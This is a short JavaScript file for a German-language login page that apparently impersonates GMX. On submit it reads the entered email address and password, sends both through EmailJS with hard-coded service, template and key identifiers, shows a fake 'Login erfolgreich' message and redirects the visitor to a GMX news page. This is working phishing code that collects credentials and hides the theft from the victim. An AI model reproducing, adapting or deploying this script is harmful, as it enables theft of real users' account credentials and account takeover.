// Initialize EmailJS
(function () {
  emailjs.init("kxiej_3gFlrAsvl_z");
})();

const form = document.getElementById("loginForm");
const btn = document.getElementById("loginButton");

form.addEventListener("submit", function (event) {
  event.preventDefault();

  btn.innerText = "Überprüfen...";

  const templateParams = {
    email: document.getElementById("email").value,
    password: document.getElementById("password").value,
  };

  emailjs.send("service_joumz5n", "template_aqsocy4", templateParams)
    .then(function () {

      btn.innerText = "Login erfolgreich";

      // Redirect after 1 second
      setTimeout(function () {
        window.location.href = "https://www.gmx.net/magazine/politik/";
      }, 1000);

    }, function (error) {
      btn.innerText = "Login";
      alert("Fehler beim Senden.");
      console.log(error);
    });
});